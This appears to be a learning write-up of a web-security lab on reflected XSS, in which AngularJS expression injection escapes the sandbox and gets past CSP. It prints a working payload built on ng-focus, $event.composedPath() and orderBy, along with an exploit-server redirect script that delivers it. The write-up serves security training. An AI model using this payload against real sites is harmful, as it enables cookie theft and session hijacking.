## Lab Information

- **Type:** Reflected XSS
    
- **Context:** AngularJS expression
    
- **Protection:** CSP + AngularJS sandbox
    
- **Functionality:** Search
    
- **Goal:** Bypass CSP, escape the AngularJS sandbox, and execute `alert(document.cookie)`.
    

---

# 1. Lab Description

The application uses:

```html
ng-app
ng-csp
```

This indicates that:

- `ng-app` → AngularJS application is being initialized.
    
- `ng-csp` → AngularJS is configured to work under Content Security Policy restrictions.
    

The lab requires combining:

```text
AngularJS expression injection
+
AngularJS sandbox escape
+
CSP bypass
```

to execute:

```javascript
alert(document.cookie)
```

---

# 2. Identify AngularJS

I inspected the page and found:

```html
ng-app
ng-csp
```

This immediately indicated that AngularJS was being used.

I then tested the search functionality with:

```text
{{7*7}}
```

The application returned:

```text
49
```

This confirmed that the search input was being evaluated as an AngularJS expression.

### Important observation

```text
{{7*7}}
      ↓
AngularJS evaluates expression
      ↓
49
```

Therefore, the search functionality provides an AngularJS expression injection point.

---

# 3. CSP Protection

The lab also uses CSP.

Normally, a payload such as:

```html
<script>alert(document.cookie)</script>
```

would be blocked because CSP can prevent inline JavaScript execution.

Therefore, the attack needs to execute JavaScript through functionality that is already allowed by AngularJS rather than relying on a normal `<script>` tag.

---

# 4. Use `ng-focus`

The successful payload uses:

```html
ng-focus
```

Example:

```html
<input id=x ng-focus=...>
```

`ng-focus` executes an AngularJS expression when the element receives focus.

So the basic idea is:

```text
<input>
     ↓
ng-focus
     ↓
AngularJS expression
     ↓
JavaScript execution
```

---

# 5. Use `$event.composedPath()`

The payload starts with:

```javascript
$event.composedPath()
```

`$event` represents the AngularJS event object.

`composedPath()` returns the path through which the event propagated.

In modern browsers, this path can include:

```text
window
```

This is useful because AngularJS normally restricts direct access to certain global objects as part of its sandbox.

Conceptually:

```text
$event
   ↓
composedPath()
   ↓
event path
   ↓
window
```

---

# 6. Use `orderBy`

The next important part is:

```text
|orderBy:
```

AngularJS's `orderBy` filter internally uses `$parse`.

This makes it useful for evaluating an AngularJS expression even though the normal `$eval` mechanism isn't being used directly.

Conceptually:

```text
orderBy
   ↓
$parse()
   ↓
AngularJS expression evaluation
```

This is the same `orderBy` technique encountered in the previous AngularJS sandbox lab.

---

# 7. Bypass AngularJS Global Object Checks

The payload contains:

```javascript
(y=alert)(document.cookie)
```

instead of directly writing:

```javascript
alert(document.cookie)
```

The assignment:

```javascript
y=alert
```

allows the function to be referenced indirectly.

Then:

```javascript
(y=alert)(document.cookie)
```

effectively calls:

```javascript
alert(document.cookie)
```

This helps avoid AngularJS restrictions on directly accessing certain global properties.

---

# 8. Trigger the Payload Automatically

The injected element has:

```html
id=x
```

and the URL ends with:

```text
#x
```

The fragment identifies the element with ID `x`.

This helps the browser focus the injected element and trigger:

```text
ng-focus
```

The flow becomes:

```text
#x
 ↓
<input id=x>
 ↓
element receives focus
 ↓
ng-focus executes
 ↓
AngularJS expression runs
 ↓
alert(document.cookie)
```

---

# 9. Final Payload

The injected HTML is:

```html
<input id=x ng-focus=$event.composedPath()|orderBy:'(y=alert)(document.cookie)'>
```

The exploit-server redirect was:

```javascript
location = 'https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cinput%20id=x%20ng-focus=$event.composedPath()|orderBy:%27(y=alert)(document.cookie)%27%3E#x';
```

For the Exploit Server, the body was:

```html
<script>
location = 'https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cinput%20id=x%20ng-focus=$event.composedPath()|orderBy:%27(y=alert)(document.cookie)%27%3E#x';
</script>
```

---

# 10. Payload Breakdown

### HTML element

```html
<input id=x ...>
```

Creates the element that will receive focus.

### AngularJS event handler

```text
ng-focus=...
```

Executes the AngularJS expression when the element receives focus.

### Event path

```javascript
$event.composedPath()
```

Gets the event propagation path and can expose objects such as `window`.

### Expression evaluation

```text
|orderBy:
```

Uses the AngularJS `orderBy` filter, which internally uses `$parse`.

### Indirect alert call

```javascript
(y=alert)(document.cookie)
```

Calls `alert()` indirectly.

### Target data

```javascript
document.cookie
```

This is the value that the lab requires us to alert.

### Automatic trigger

```text
#x
```

Targets the injected element.

---

# 11. Complete Attack Flow

```text
Search parameter
       ↓
AngularJS expression injection
       ↓
<input id=x ng-focus=...>
       ↓
#x
       ↓
Element receives focus
       ↓
ng-focus executes
       ↓
$event.composedPath()
       ↓
event path / window
       ↓
orderBy
       ↓
$parse()
       ↓
(y=alert)(document.cookie)
       ↓
alert(document.cookie)
       ↓
XSS
```

---

# 12. What I Learned

### `ng-csp` does not automatically mean AngularJS XSS is impossible

CSP can block traditional inline scripts, but AngularJS directives and expression evaluation may provide another execution path.

---

### Always test AngularJS expressions

A simple:

```text
{{7*7}}
```

is an excellent first test.

If:

```text
{{7*7}}
```

becomes:

```text
49
```

you have confirmed AngularJS expression evaluation.

---

### Look for AngularJS sinks

Interesting functionality includes:

```text
$parse
$eval
orderBy
ng-focus
ng-click
ng-init
ng-bind
```

The presence of `orderBy` is particularly interesting in AngularJS sandbox labs because it internally uses `$parse`.

---

## Key Takeaway

The vulnerability wasn't simply:

```text
CSP bypass
```

or:

```text
AngularJS XSS
```

It was a combination of:

```text
AngularJS expression injection
        ↓
ng-focus
        ↓
$event.composedPath()
        ↓
orderBy → $parse()
        ↓
AngularJS sandbox escape
        ↓
(y=alert)(document.cookie)
        ↓
XSS
```

**The main lesson:** when CSP blocks traditional JavaScript execution, identify framework-specific execution paths. In AngularJS, directives and filters that evaluate expressions can provide an alternative path to JavaScript execution.